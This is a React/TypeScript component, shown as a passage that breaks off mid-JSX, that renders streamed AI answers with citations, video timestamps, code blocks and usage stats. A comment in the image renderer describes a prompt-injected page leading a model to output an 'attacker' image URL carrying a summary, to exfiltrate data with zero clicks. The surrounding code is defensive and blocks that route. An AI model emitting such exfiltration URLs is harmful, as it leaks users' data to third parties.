import React, { memo, useMemo, useState } from 'react';
import type { Components } from 'react-markdown';
import ReactMarkdown from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { AnimatePresence, m } from 'motion/react';
import {
  Check,
  ChevronDown,
  Copy,
  ExternalLink,
  FileText,
  Info,
  LayoutGrid,
  RotateCcw,
  Share,
} from 'lucide-react';
import type {
  ChatMessage,
  IUIViewStateEntry,
  PageContext,
  PageParagraph,
  VideoFrameCaptureResult,
  VideoMeta,
} from '../types';
import { extractDomain, sanitizeHttpUrl } from '../lib/webSearchRouting';
import { rehypeLiteHighlight } from '../lib/rehypeLiteHighlight';
import { preprocessMarkdownForCjk, remarkCjkEmphasis } from '../lib/remarkCjkEmphasis';
import { extractFollowUps } from '../lib/prompts';
import { splitQuote } from '../lib/quote';
import {
  hasIntelligentUIBlocks,
  parseMessageSegments,
  segmentsToCleanMarkdown,
} from '../lib/iui';
import {
  buildVideoMarkdownParts,
  hasVideoFrameMarkers,
  stripVideoFramesToMarkdown,
} from '../lib/videoKeyframes';
import { computeMessageTokenSpeed, formatTokenSpeed } from '../lib/contextUsage';
import { EASE_FUNCTIONAL, LIST_ITEM_VARIANTS, POPOVER_VARIANTS } from '../lib/motion';
import { localizePromptNameById, useI18n } from '../lib/i18n';
import { getSourceNumber } from '../lib/multiTab';
import { formatTimestamp, parseTimestampToSeconds } from '../lib/extractors/common';
import { Citation, CiteMark, TimeCitation } from './Citation';
import { ReadingLoader } from './FeatherMark';
import { ThinkingTrace } from './ThinkingTrace';
import { IntelligentUIBlock } from './iui/IntelligentUIBlock';
import { VideoFrameCard } from './VideoFrameCard';

interface StreamingMessageProps {
  message: ChatMessage;
  isFirstMessage?: boolean;
  isVideo?: boolean;
  videoKeyframesEnabled?: boolean;
  tabId?: number;
  videoMeta?: VideoMeta;
  paragraphs: PageParagraph[];
  /** Ordered source pages in Multi-Tab Chat mode (source 1..N) for `[s-p]` cross-tab citations */
  sources?: PageContext[];
  showThinkingTrace: boolean;
  onCiteClick: (index: number, snippet?: string, sourceIndex?: number) => void;
  onSeekVideo?: (seconds: number) => void;
  onSeekVideoCapture?: (seconds: number) => Promise<VideoFrameCaptureResult | null>;
  onFollowUpClick: (question: string) => void;
  onRegenerate: (messageId: string) => void;
  onCopy: (text: string) => void;
  onShareTelegraph?: (messageId: string) => void;
  onViewStateChange?: (entry: IUIViewStateEntry) => void;
}

export interface ResolvedSourceCitation {
  sourceIndex: number;
  sourceTitle: string;
  para: PageParagraph;
}

interface ResolvedCitationItem {
  key: string;
  idx: number;
  para: PageParagraph;
  sourceIndex?: number;
  sourceTitle?: string;
}

type CiteClickHandler = (index: number, snippet?: string, sourceIndex?: number) => void;

function CitationCluster({
  items,
  onCiteClick,
  isZh,
}: {
  items: ResolvedCitationItem[];
  onCiteClick: CiteClickHandler;
  isZh: boolean;
}) {
  const [expanded, setExpanded] = useState(false);
  const shown = expanded ? items : items.slice(0, 1);
  const extraCount = items.length - shown.length;

  return (
    <>
      {shown.map((item) => (
        <Citation
          key={item.key}
          index={item.idx}
          para={item.para}
          sourceIndex={item.sourceIndex}
          sourceTitle={item.sourceTitle}
          onCiteClick={onCiteClick}
        />
      ))}
      {extraCount > 0 && (
        <CiteMark
          onClick={() => setExpanded(true)}
          title={isZh ? `还有 ${extraCount} 处引用` : `${extraCount} more citations`}
        >
          +{extraCount}
        </CiteMark>
      )}
    </>
  );
}

const CITE_ATOM = '(?:\\d{1,2}-\\d{1,3}|\\d{1,3})';
const CITE_CLUSTER_PATTERN =
  `\\[${CITE_ATOM}(?:\\s*[,，、]\\s*${CITE_ATOM})*\\](?:\\s*[,，、]?\\s*\\[${CITE_ATOM}(?:\\s*[,，、]\\s*${CITE_ATOM})*\\])*`;
const TEXT_CITE_TOKEN_RE = new RegExp(`(${CITE_CLUSTER_PATTERN})`, 'g');
const VIDEO_CITE_TOKEN_RE = new RegExp(
  `(${CITE_CLUSTER_PATTERN}|\\[\\d{1,2}:\\d{2}(?::\\d{2})?\\]|[（(]\\d{1,2}:\\d{2}(?::\\d{2})?[)）])`,
  'g',
);

function parseCitationCluster(
  token: string,
  paragraphMap: Map<number, PageParagraph>,
  sourceCitationMap?: Map<string, ResolvedSourceCitation>,
): ResolvedCitationItem[] | null {
  const bracketRe = new RegExp(`\\[${CITE_ATOM}(?:\\s*[,，、]\\s*${CITE_ATOM})*\\]`, 'g');
  const bracketMatches = token.match(bracketRe);
  if (!bracketMatches || bracketMatches.length === 0) return null;

  const resolved: ResolvedCitationItem[] = [];
  const seen = new Set<string>();
  const atomRe = /\d{1,2}-\d{1,3}|\d{1,3}/g;

  for (const bracket of bracketMatches) {
    const atoms = bracket.match(atomRe);
    if (!atoms || atoms.length === 0) continue;

    const lookupAtom = (raw: string): ResolvedCitationItem | null => {
      if (raw.includes('-')) {
        if (!sourceCitationMap) return null;
        const entry = sourceCitationMap.get(raw);
        if (!entry) return null;
        return {
          key: raw,
          idx: entry.para.index,
          para: entry.para,
          sourceIndex: entry.sourceIndex,
          sourceTitle: entry.sourceTitle,
        };
      }
      const idx = Number(raw);
      const para = paragraphMap.get(idx);
      if (!para) return null;
      return { key: `0-${idx}`, idx, para };
    };

    // For comma-joined brackets like [1, 2], require every item to resolve so ordinary prose arrays like [0, 1] are untouched.
    if (atoms.length > 1 && atoms.some((a) => !lookupAtom(a))) {
      return null;
    }
    for (const raw of atoms) {
      const item = lookupAtom(raw);
      if (!item || seen.has(item.key)) continue;
      seen.add(item.key);
      resolved.push(item);
    }
  }

  return resolved.length > 0 ? resolved : null;
}

function renderTextWithCitations(
  text: string,
  paragraphMap: Map<number, PageParagraph>,
  onCiteClick: (index: number, snippet?: string, sourceIndex?: number) => void,
  isZh: boolean,
  isVideo?: boolean,
  onSeekVideo?: (seconds: number) => void,
  sourceCitationMap?: Map<string, ResolvedSourceCitation>,
): React.ReactNode {
  const tokenRegex = isVideo && onSeekVideo ? VIDEO_CITE_TOKEN_RE : TEXT_CITE_TOKEN_RE;

  const parts = text.split(tokenRegex);
  if (parts.length === 1) return text;

  return parts.map((part, i) => {
    if (!part) return null;

    if (part.startsWith('[') && !part.includes(':')) {
      const cluster = parseCitationCluster(part, paragraphMap, sourceCitationMap);
      if (cluster) {
        return (
          <CitationCluster
            key={`cite-${cluster[0].key}-${i}`}
            items={cluster}
            onCiteClick={onCiteClick}
            isZh={isZh}
          />
        );
      }
      return part;
    }

    if (isVideo && onSeekVideo) {
      const tsMatch = part.match(/^[\[(（](\d{1,2}:\d{2}(?::\d{2})?)[\])）]$/);
      if (tsMatch) {
        const seconds = parseTimestampToSeconds(tsMatch[1]);
        if (seconds !== null) {
          return (
            <TimeCitation
              key={`ts-${seconds}-${i}`}
              label={formatTimestamp(seconds)}
              seconds={seconds}
              onSeek={onSeekVideo}
            />
          );
        }
      }
    }

    // The next part is a citation: a no-break space keeps it on the line of the last word
    return i + 1 < parts.length ? part.replace(/ +$/, '\u00a0') : part;
  });
}

function injectCitations(
  children: React.ReactNode,
  paragraphMap: Map<number, PageParagraph>,
  onCiteClick: (index: number, snippet?: string, sourceIndex?: number) => void,
  isZh: boolean,
  isVideo?: boolean,
  onSeekVideo?: (seconds: number) => void,
  sourceCitationMap?: Map<string, ResolvedSourceCitation>,
): React.ReactNode {
  return React.Children.map(children, (child) => {
    if (typeof child === 'string') {
      return renderTextWithCitations(
        child,
        paragraphMap,
        onCiteClick,
        isZh,
        isVideo,
        onSeekVideo,
        sourceCitationMap,
      );
    }
    if (React.isValidElement<{ children?: React.ReactNode }>(child)) {
      if (child.type === 'code' || child.type === 'pre') {
        return child;
      }
      if (child.props.children) {
        return React.cloneElement(child, {
          children: injectCitations(
            child.props.children,
            paragraphMap,
            onCiteClick,
            isZh,
            isVideo,
            onSeekVideo,
            sourceCitationMap,
          ),
        });
      }
    }
    return child;
  });
}

function extractTextContent(node: React.ReactNode): string {
  if (typeof node === 'string' || typeof node === 'number') return String(node);
  if (Array.isArray(node)) return node.map(extractTextContent).join('');
  if (React.isValidElement<{ children?: React.ReactNode }>(node)) {
    return extractTextContent(node.props.children);
  }
  return '';
}

function extractCodeLanguage(children: React.ReactNode): string {
  const first = Array.isArray(children) ? children[0] : children;
  if (React.isValidElement<{ className?: string }>(first) && first.props.className) {
    const match = first.props.className.match(/language-([a-z0-9+#.-]+)/i);
    if (match) return match[1].toLowerCase();
  }
  return 'code';
}

function CodeBlock({
  children,
  onCopy,
}: {
  children?: React.ReactNode;
  onCopy: (text: string) => void;
}) {
  const { t } = useI18n();
  const [copied, setCopied] = useState(false);
  const language = extractCodeLanguage(children);

  const handleCopyCode = () => {
    const raw = extractTextContent(children).replace(/\n$/, '');
    if (!raw) return;
    onCopy(raw);
    setCopied(true);
    window.setTimeout(() => setCopied(false), 1600);
  };

  return (
    <div
      className="my-3 rounded-[12px] overflow-hidden"
      style={{ backgroundColor: 'var(--bg-subtle)' }}
    >
      <div className="ui-field flex items-center justify-between gap-2 pl-3.5 pr-1.5 pt-1.5 -mb-1.5">
        <span className="ui-sub font-mono select-none truncate">{language}</span>
        <button
          type="button"
          onClick={handleCopyCode}
          className="ui-ib ui-ib-sm fm-pressable"
          title={copied ? t('已复制', 'Copied') : t('复制代码', 'Copy code')}
          aria-label={t('复制代码', 'Copy code')}
        >
          {copied ? (
            <Check strokeWidth={2} className="w-[15px] h-[15px]" />
          ) : (
            <Copy strokeWidth={1.6} className="w-[15px] h-[15px]" />
          )}
        </button>
      </div>
      <pre>{children}</pre>
    </div>
  );
}

const REHYPE_PLUGINS = [rehypeLiteHighlight];
const REMARK_PLUGINS: NonNullable<React.ComponentProps<typeof ReactMarkdown>['remarkPlugins']> = [
  [remarkGfm, { singleTilde: false }],
  remarkCjkEmphasis,
];

function isOverviewHeading(children: React.ReactNode): boolean {
  return /^(概述|总览|导语|核心结论|overview|tl;?dr)$/i.test(extractTextContent(children).trim());
}

interface MarkdownSegmentProps {
  md: string;
  paragraphMap: Map<number, PageParagraph>;
  sourceCitationMap?: Map<string, ResolvedSourceCitation>;
  onCiteClick: (index: number, snippet?: string, sourceIndex?: number) => void;
  onCopy: (text: string) => void;
  isZh: boolean;
  isVideo?: boolean;
  onSeekVideo?: (seconds: number) => void;
}

/**
 * Memoized markdown renderer: `components` stays referentially stable so react-markdown does not
 * remount every subtree per token, and unchanged (already finished) segments skip re-parsing entirely.
 */
const MarkdownSegment = memo(function MarkdownSegment({
  md,
  paragraphMap,
  sourceCitationMap,
  onCiteClick,
  onCopy,
  isZh,
  isVideo,
  onSeekVideo,
}: MarkdownSegmentProps) {
  const components = useMemo<Components>(
    () => ({
      pre: ({ children }) => <CodeBlock onCopy={onCopy}>{children}</CodeBlock>,
      table: ({ children }) => (
        <div className="overflow-x-auto my-2">
          <table>{children}</table>
        </div>
      ),
      h2: ({ children }) => (
        <h2 data-overview-heading={isOverviewHeading(children) ? 'true' : undefined}>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}
        </h2>
      ),
      h3: ({ children }) => (
        <h3 data-overview-heading={isOverviewHeading(children) ? 'true' : undefined}>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}
        </h3>
      ),
      h4: ({ children }) => (
        <h4 data-overview-heading={isOverviewHeading(children) ? 'true' : undefined}>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}
        </h4>
      ),
      p: ({ children }) => (
        <p>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}</p>
      ),
      li: ({ children }) => (
        <li>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}</li>
      ),
      blockquote: ({ children }) => (
        <blockquote>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}
        </blockquote>
      ),
      td: ({ children }) => (
        <td>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}</td>
      ),
      th: ({ children }) => (
        <th>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo, sourceCitationMap)}</th>
      ),
      a: ({ href, children }) => {
        const safeHref = sanitizeHttpUrl(href);
        if (!safeHref) {
          return <span>{children}</span>;
        }
        return (
          <a
            href={safeHref}
            target="_blank"
            rel="noopener noreferrer"
            className="underline underline-offset-[3px] decoration-[var(--border-strong)] hover:decoration-current"
            style={{ color: 'var(--ac)' }}
          >
            {children}
          </a>
        );
      },
      // Never auto-load remote images from model output: a prompt-injected page could make the model
      // emit ![](https://attacker/?d=<summary>) and exfiltrate data with zero clicks. Render a link instead.
      img: ({ src, alt }) => {
        const safeSrc = sanitizeHttpUrl(typeof src === 'string' ? src : undefined);
        const label = alt?.trim() || (safeSrc ? extractDomain(safeSrc) : '') || (isZh ? '图片' : 'image');
        if (!safeSrc) return <span>{label}</span>;
        return (
          <a
            href={safeSrc}
            target="_blank"
            rel="noopener noreferrer"
            className="underline underline-offset-[3px] decoration-[var(--border-strong)] hover:decoration-current"
            style={{ color: 'var(--ac)' }}
          >
            {isZh ? `[图片] ${label}` : `[Image] ${label}`}
          </a>
        );
      },
    }),
    [paragraphMap, sourceCitationMap, onCiteClick, onCopy, isZh, isVideo, onSeekVideo],
  );

  const processedMd = useMemo(() => preprocessMarkdownForCjk(md), [md]);

  return (
    <div className="zephyr-md">
      <ReactMarkdown remarkPlugins={REMARK_PLUGINS} rehypePlugins={REHYPE_PLUGINS} components={components}>
        {processedMd}
      </ReactMarkdown>
    </div>
  );
});

export const StreamingMessage = memo(function StreamingMessage({
  message,
  isFirstMessage = false,
  isVideo = false,
  videoKeyframesEnabled = true,
  tabId,
  videoMeta,
  paragraphs,
  sources,
  showThinkingTrace,
  onCiteClick,
  onSeekVideo,
  onSeekVideoCapture,
  onFollowUpClick,
  onRegenerate,
  onCopy,
  onShareTelegraph,
  onViewStateChange,
}: StreamingMessageProps) {
  const { locale, isZh, t } = useI18n();
  const [copied, setCopied] = useState(false);
  const [showPlainText, setShowPlainText] = useState(false);
  const [expandWebSources, setExpandWebSources] = useState(false);
  const [telemetryHover, setTelemetryHover] = useState(false);
  const [telemetryPinned, setTelemetryPinned] = useState(false);
  const [telemetryBelow, setTelemetryBelow] = useState(false);
  const showTelemetry = telemetryHover || telemetryPinned;
  const openTelemetry = (button: HTMLElement) => {
    // Short answers sit near the top, where the popover would be cut off by the header
    setTelemetryBelow(button.getBoundingClientRect().top < 270);
    setTelemetryHover(true);
  };

  const paragraphMap = useMemo(() => {
    const map = new Map<number, PageParagraph>();
    for (const p of paragraphs) map.set(p.index, p);
    return map;
  }, [paragraphs]);

  const sourceCitationMap = useMemo(() => {
    if (!sources || sources.length <= 1) return undefined;
    const map = new Map<string, ResolvedSourceCitation>();
    sources.forEach((src, sIdx) => {
      const sourceIndex = getSourceNumber(src, sIdx);
      const sourceTitle = src.title || src.url;
      for (const para of src.paragraphs) {
        map.set(`${sourceIndex}-${para.index}`, {
          sourceIndex,
          sourceTitle,
          para,
        });
      }
    });
    return map;
  }, [sources]);

  const cleanText = useMemo(
    () =>
      message.role === 'assistant'
        ? extractFollowUps(message.content).cleanText
        : '',
    [message.role, message.content],
  );

  const segments = useMemo(
    () => (message.role === 'assistant' ? parseMessageSegments(cleanText) : []),
    [message.role, cleanText],
  );
  const hasIUI = useMemo(() => hasIntelligentUIBlocks(segments), [segments]);
  const isStreaming = message.status === 'streaming';
  const canAutoInjectFrames = Boolean(
    isVideo &&
      videoKeyframesEnabled &&
      videoMeta &&
      videoMeta.subtitleSource !== 'description' &&
      videoMeta.subtitleSource !== 'none',
  );
  const renderedMarkdownParts = useMemo(() => {
    // Zero per-token allocation/scanning overhead while streaming
    if (isStreaming || !isVideo || message.role !== 'assistant') return null;
    const map = new Map<number, ReturnType<typeof buildVideoMarkdownParts>>();
    // Track whether any markdown segment ends up containing frames
    let totalFrames = 0;
    segments.forEach((seg, idx) => {
      if (seg.kind !== 'markdown') return;
      const parts = buildVideoMarkdownParts(seg.content, {
        isStreaming: false,
        autoKeyframes: canAutoInjectFrames && totalFrames === 0,
        paragraphMap,
        durationSec: videoMeta?.durationSec,
      });
      totalFrames += parts.filter((p) => p.kind === 'frame').length;
      map.set(idx, parts);
    });
    return { map, totalFrames };
  }, [isStreaming, isVideo, message.role, segments, canAutoInjectFrames, paragraphMap, videoMeta?.durationSec]);

  const hasExplicitFrames = useMemo(
    () => Boolean(!isStreaming && isVideo && hasVideoFrameMarkers(cleanText)),
    [isStreaming, isVideo, cleanText],
  );
  const hasFrames = hasExplicitFrames || Boolean(renderedMarkdownParts && renderedMarkdownParts.totalFrames > 0);
  const hasRichView = hasIUI || hasFrames;
  // Plain-markdown export is only needed for the plain view / copy; avoid re-deriving it per token
  const plainMarkdown = useMemo(() => {
    if (!showPlainText) return cleanText;
    const base = hasIUI ? segmentsToCleanMarkdown(segments) : cleanText;
    return hasExplicitFrames ? stripVideoFramesToMarkdown(base) : base;
  }, [hasIUI, hasExplicitFrames, showPlainText, segments, cleanText]);

  if (message.hidden) {
    if (isFirstMessage) return null;
    const inferredBuiltinId =
      message.displayPromptId ||
      (message.displayPromptName === '默认总结'
        ? 'builtin-summary'
        : message.displayPromptName === '精简速览'
          ? 'builtin-tldr'
          : message.displayPromptName === '深度拆解'
            ? 'builtin-deep'
            : message.displayPromptName === '技术拆解'
              ? 'builtin-tech'
              : 'custom');
    const displayDividerName = message.displayPromptName
      ? localizePromptNameById(inferredBuiltinId, message.displayPromptName, locale)
      : undefined;

    return (
      <m.div
        variants={LIST_ITEM_VARIANTS}
        initial="initial"
        animate="animate"
        className="flex items-center gap-3 pt-1 select-none"
        role="separator"
      >
        <span className="h-px flex-1" style={{ backgroundColor: 'var(--border-subtle)' }} />
        {displayDividerName && <span className="ui-sub shrink-0">{displayDividerName}</span>}
        <span className="h-px flex-1" style={{ backgroundColor: 'var(--border-subtle)' }} />
      </m.div>
    );
  }

  if (message.role === 'user') {
    const { quote, question } = splitQuote(message.content);
    return (
      <m.div
        variants={LIST_ITEM_VARIANTS}
        initial="initial"
        animate="animate"
        className="flex justify-end"
      >
        <div
          className="max-w-[86%] rounded-[16px] px-3.5 py-[7px] leading-[1.7]"
          style={{
            fontSize: 'var(--zephyr-content-font-size, 14px)',
            backgroundColor: 'var(--bg-subtle)',
          }}
        >
          {message.displayPromptName && (
            <div className="ui-sub">
              {localizePromptNameById(
                message.displayPromptId || 'custom',
                message.displayPromptName,
                locale,
              )}
            </div>
          )}
          {quote && (
            <div
              className="line-clamp-4 my-1 pl-2.5 border-l-2 text-[13px] leading-[1.6] break-words"
              style={{ borderColor: 'var(--border-strong)', color: 'var(--text-muted)' }}
              title={quote}
            >
              {quote}
            </div>
          )}
          <div className="whitespace-pre-wrap break-words">{question}</div>
        </div>
      </m.div>
    );
  }

  const isLoadingImages = Boolean(
    isStreaming && message.steps?.some((s) => s.id === 'step-images' && s.status === 'running'),
  );
  const isSearchingWeb = Boolean(
    isStreaming && message.steps?.some((s) => s.id === 'step-web-search' && s.status === 'running'),
  );
  const webSources = (message.webSources || []).filter((src) => sanitizeHttpUrl(src.url));

  const totalTokens =
    message.usage && (message.usage.inputTokens || message.usage.outputTokens)
      ? (message.usage.inputTokens || 0) + (message.usage.outputTokens || 0)
      : undefined;
  const cachedTokens =
    message.usage?.cachedInputTokens && message.usage.cachedInputTokens > 0
      ? message.usage.cachedInputTokens
      : undefined;
  const cacheHitPct =
    cachedTokens && message.usage?.inputTokens && message.usage.inputTokens > 0
      ? Math.min(100, Math.round((cachedTokens / message.usage.inputTokens) * 100))
      : undefined;
  const tokenSpeed = !isStreaming ? computeMessageTokenSpeed(message) : null;
  const statRows: Array<[string, string]> = [];
  if (message.modelLabel) statRows.push([t('模型', 'Model'), message.modelLabel]);
  if (totalTokens !== undefined) {
    statRows.push([t('总用量', 'Total'), `${totalTokens.toLocaleString()} token`]);
  }
  if (message.usage?.inputTokens !== undefined) {
    statRows.push([
      t('输入 / 输出', 'In / out'),
      `${message.usage.inputTokens.toLocaleString()} / ${(message.usage.outputTokens || 0).toLocaleString()}`,
    ]);
  }
  if (cachedTokens !== undefined) {
    statRows.push([
      t('缓存命中', 'Cache hit'),
      `${cachedTokens.toLocaleString()}${cacheHitPct !== undefined ? ` (${cacheHitPct}%)` : ''}`,
    ]);
  }
  if (message.durationMs !== undefined) {
    statRows.push([
      t('耗时', 'Time'),
      t(`${(message.durationMs / 1000).toFixed(1)} 秒`, `${(message.durationMs / 1000).toFixed(1)}s`),
    ]);
  }
  if (tokenSpeed) {
    statRows.push([
      t('生成速度', 'Speed'),
      `${tokenSpeed.source === 'estimate' ? '~' : ''}${formatTokenSpeed(tokenSpeed.tokensPerSec)}`,
    ]);
  }

  const handleCopy = () => {
    const base = hasIUI ? segmentsToCleanMarkdown(segments) : cleanText;
    onCopy(hasExplicitFrames ? stripVideoFramesToMarkdown(base) : base);
    setCopied(true);
    window.setTimeout(() => setCopied(false), 1600);
  };

  const renderMarkdownBlock = (md: string, key: string) => (
    <MarkdownSegment
      key={key}
      md={md}
      paragraphMap={paragraphMap}
      sourceCitationMap={sourceCitationMap}
      onCiteClick={onCiteClick}
      onCopy={onCopy}
      isZh={isZh}
      isVideo={isVideo}
      onSeekVideo={onSeekVideo}
    />
  );

  const renderMarkdownWithVideoFrames = (md: string, segIdx: number, keyPrefix: string) => {
    if (isStreaming) {
      const displayMd =
        isVideo && md.includes('[[')
          ? buildVideoMarkdownParts(md, { isStreaming: true, autoKeyframes: false })
              .map((p) => (p.kind === 'markdown' ? p.content : ''))
              .join('')
          : md;
      return renderMarkdownBlock(displayMd, keyPrefix);
    }
    const parts = renderedMarkdownParts?.map.get(segIdx);
    if (!parts || (parts.length === 1 && parts[0].kind === 'markdown')) {
      return renderMarkdownBlock(parts?.[0]?.kind === 'markdown' ? parts[0].content : md, keyPrefix);
    }
    return (
      <div key={keyPrefix} className="space-y-2">
        {parts.map((part, pIdx) =>
          part.kind === 'markdown' ? (
            renderMarkdownBlock(part.content, `${keyPrefix}-md-${pIdx}`)
          ) : (
            <VideoFrameCard
              key={`${keyPrefix}-frame-${part.frame.seconds}-${pIdx}`}
              seconds={part.frame.seconds}
              timestamp={part.frame.timestamp}
              caption={part.frame.caption}
              tabId={tabId}
              videoMeta={videoMeta}
              onSeekAndCapture={onSeekVideoCapture}
            />
          ),
        )}
      </div>
    );
  };

  return (
    <m.div
      variants={LIST_ITEM_VARIANTS}
      initial="initial"
      animate="animate"
      className="group"
    >
      {showThinkingTrace || Boolean(message.thinking?.trim()) ? (
        <ThinkingTrace
          steps={message.steps}
          thinking={message.thinking}
          isStreaming={isStreaming}
          startedAt={message.createdAt}
          durationMs={message.durationMs}
        />
      ) : (
        isStreaming &&
        !cleanText && (
          <div className="mb-3">
            <ReadingLoader
              label={
                isLoadingImages
                  ? t('正在读取图片', 'Reading images')
                  : isSearchingWeb
                    ? t('正在联网检索', 'Searching the web')
                    : t('正在写回答', 'Writing')
              }
              startedAt={message.createdAt}
            />
          </div>
        )
      )}

      {cleanText && (
        showPlainText && hasRichView ? (
          renderMarkdownBlock(plainMarkdown, 'plain-md')
        ) : (
          <div className="space-y-5">
            {segments.map((seg, idx) =>
              seg.kind === 'markdown' ? (
                renderMarkdownWithVideoFrames(seg.content, idx, `md-${idx}`)
              ) : (seg.isClosed || !isStreaming) && seg.widgets.length === 0 ? (
                // Unparseable / unknown block: fall back to showing the raw payload rather than dropping it
                seg.raw.trim() ? renderMarkdownBlock(`\`\`\`json\n${seg.raw.trim()}\n\`\`\``, `iui-raw-${idx}`) : null
              ) : (
                <IntelligentUIBlock
                  key={`iui-${idx}`}
                  messageId={message.id}
                  segmentIndex={idx}
                  widgets={seg.widgets}
                  isClosed={seg.isClosed || !isStreaming}
                  hasPartialTail={seg.hasPartialTail}
                  paragraphMap={paragraphMap}
                  sourceCitationMap={sourceCitationMap}
                  onCiteClick={onCiteClick}
                  onSeekVideo={isVideo ? onSeekVideo : undefined}
                  onAsk={onFollowUpClick}
                  onViewStateChange={onViewStateChange}
                />
              ),
            )}
          </div>
        )
      )}

      {message.status === 'error' && message.error && (
        <div className="ui-note ui-note-error mt-3 !items-start">
          <div className="min-w-0 flex-1 break-words">{message.error}</div>
          <button
            type="button"
            onClick={() => onRegenerate(message.id)}
            className="ui-link !text-current leading-[1.5]"
          >
            {t('重试', 'Retry')}
          </button>
        </div>
      )}

      {message.status === 'done' && message.finishReason && (
        <div className="ui-note ui-note-warn mt-3">
          {message.finishReason === 'length'
            ? t(
                '达到单次输出上限，回答没写完。点底栏的模型名，在「回答参数」里调高。',
                'The answer hit the output limit. Click the model name below and raise it in Answer settings.',
              )
            : message.finishReason === 'content_filter'
              ? t('部分内容被模型的安全策略拦截', 'Part of the answer was blocked by a safety filter')
              : t('连接提前结束，回答可能不完整', 'The connection ended early; the answer may be incomplete')}
        </div>
      )}

      {message.notices && message.notices.length > 0 && (
        <div className="ui-sub mt-2 space-y-0.5">
          {message.notices.map((n) => (
            <div key={n}>{n}</div>
          ))}
        </div>
      )}

      {message.status === 'aborted' && (
        <div className="ui-sub mt-2">{t('已停止生成', 'Stopped')}</div>
      )}

      {!isStreaming && (cleanText || message.status === 'error') && (
        <div className="relative flex items-center mt-2 -ml-[7px]">
          {cleanText && (
            <button
              type="button"
              onClick={handleCopy}
              title={copied ? t('已复制', 'Copied') : t('复制', 'Copy')}
              aria-label={t('复制', 'Copy')}
              className="ui-ib ui-ib-sm fm-pressable"
            >
              {copied ? (
                <Check strokeWidth={2} className="w-4 h-4" />
              ) : (
                <Copy strokeWidth={1.6} className="w-4 h-4" />
              )}
            </button>
          )}
          <button
            type="button"
            onClick={() => onRegenerate(message.id)}
            title={t('重新生成', 'Regenerate')}
            aria-label={t('重新生成', 'Regenerate')}
            className="ui-ib ui-ib-sm fm-pressable"
          >
            <RotateCcw strokeWidth={1.6} className="w-4 h-4" />
          </button>
          {hasRichView && (
            <button
              type="button"
              onClick={() => setShowPlainText((v) => !v)}
              title={
                showPlainText
                  ? t('显示视图和图片', 'Show views and images')
                  : t('只看文字', 'Text only')
              }
              aria-label={t('只看文字', 'Text only')}
              aria-pressed={showPlainText}
              className="ui-ib ui-ib-sm fm-pressable"
            >
              {showPlainText ? (
                <LayoutGrid strokeWidth={1.6} className="w-4 h-4" />
              ) : (
                <FileText strokeWidth={1.6} className="w-4 h-4" />
              )}
            </button>
          )}
          {cleanText && onShareTelegraph && (
            <button
              type="button"
              onClick={() => onShareTelegraph(message.id)}
              title={
                message.telegraph?.url
                  ? t('已发布，查看链接或更新', 'Published; view the link or update it')
                  : t('发布为公开网页', 'Publish as a public page')
              }
              aria-label={t('发布为公开网页', 'Publish as a public page')}
              className="ui-ib ui-ib-sm fm-pressable"
            >
              <Share strokeWidth={1.6} className="w-4 h-4" />
              {message.telegraph?.url && (
                <span className="absolute top-1 right-1 w-1.5 h-1.5 rounded-full bg-[var(--success)]" />
              )}
            </button>
          )}
          {statRows.length > 0 && (
            <button
              type="button"
              onMouseEnter={(e) => openTelemetry(e.currentTarget)}
              onMouseLeave={() => setTelemetryHover(false)}
              onClick={() => setTelemetryPinned((v) => !v)}
              onFocus={(e) => openTelemetry(e.currentTarget)}
              onBlur={() => {
                setTelemetryHover(false);
                setTelemetryPinned(false);
              }}
              aria-label={t('用量与耗时', 'Usage and timing')}
              aria-expanded={showTelemetry}
              className="ui-ib ui-ib-sm fm-pressable"
            >
              <Info strokeWidth={1.6} className="w-4 h-4" />
            </button>
          )}

          <AnimatePresence>
            {showTelemetry && (
              <m.div
                key="telemetry-popover"
                role="tooltip"
                variants={POPOVER_VARIANTS}
                initial="initial"
                animate="animate"
                exit="exit"
                className={`ui-pop absolute left-[7px] z-30 w-[240px] px-3.5 py-2.5 text-[13px] pointer-events-none ${
                  telemetryBelow
                    ? 'origin-top-left top-full mt-1.5'
                    : 'origin-bottom-left bottom-full mb-1.5'
                }`}
              >
                {statRows.map(([label, value]) => (
                  <div key={label} className="flex items-baseline justify-between gap-3 py-0.5">
                    <span className="shrink-0" style={{ color: 'var(--text-muted)' }}>
                      {label}
                    </span>
                    <span className="font-mono-tabular truncate">{value}</span>
                  </div>
                ))}
              </m.div>
            )}
          </AnimatePresence>

          <span className="flex-1" />

          {webSources.length > 0 && (
            <button
              type="button"
              onClick={() => setExpandWebSources((v) => !v)}
              aria-expanded={expandWebSources}
              className="ui-sub inline-flex items-center gap-1 min-h-[30px] hover:text-[var(--text-primary)] aria-expanded:text-[var(--text-primary)] cursor-pointer"
            >
              {t(`${webSources.length} 个网页来源`, `${webSources.length} web sources`)}
              <ChevronDown
                strokeWidth={1.6}
                className={`w-[13px] h-[13px] transition-transform duration-150 ${
                  expandWebSources ? 'rotate-180' : ''
                }`}
              />
            </button>
          )}
        </div>
      )}

      <AnimatePresence initial={false}>
        {!isStreaming && expandWebSources && webSources.length > 0 && (
          <m.div
            key="web-sources-list"
            initial={{ height: 0, opacity: 0 }}
            animate={{
              height: 'auto',
              opacity: 1,
              transition: {
                height: { duration: 0.2, ease: EASE_FUNCTIONAL },
                opacity: { duration: 0.16, delay: 0.04 },
              },
            }}
            exit={{
              height: 0,
              opacity: 0,
              transition: {
                opacity: { duration: 0.1 },
                height: { duration: 0.16, delay: 0.04, ease: EASE_FUNCTIONAL },
              },
            }}
            className="overflow-hidden"
          >
            <div className="pt-1">
              {webSources.map((src, sIdx) => {
                const safeUrl = sanitizeHttpUrl(src.url)!;
                return (
                  <a
                    key={`${safeUrl}-${sIdx}`}
                    href={safeUrl}
                    target="_blank"
                    rel="noopener noreferrer"
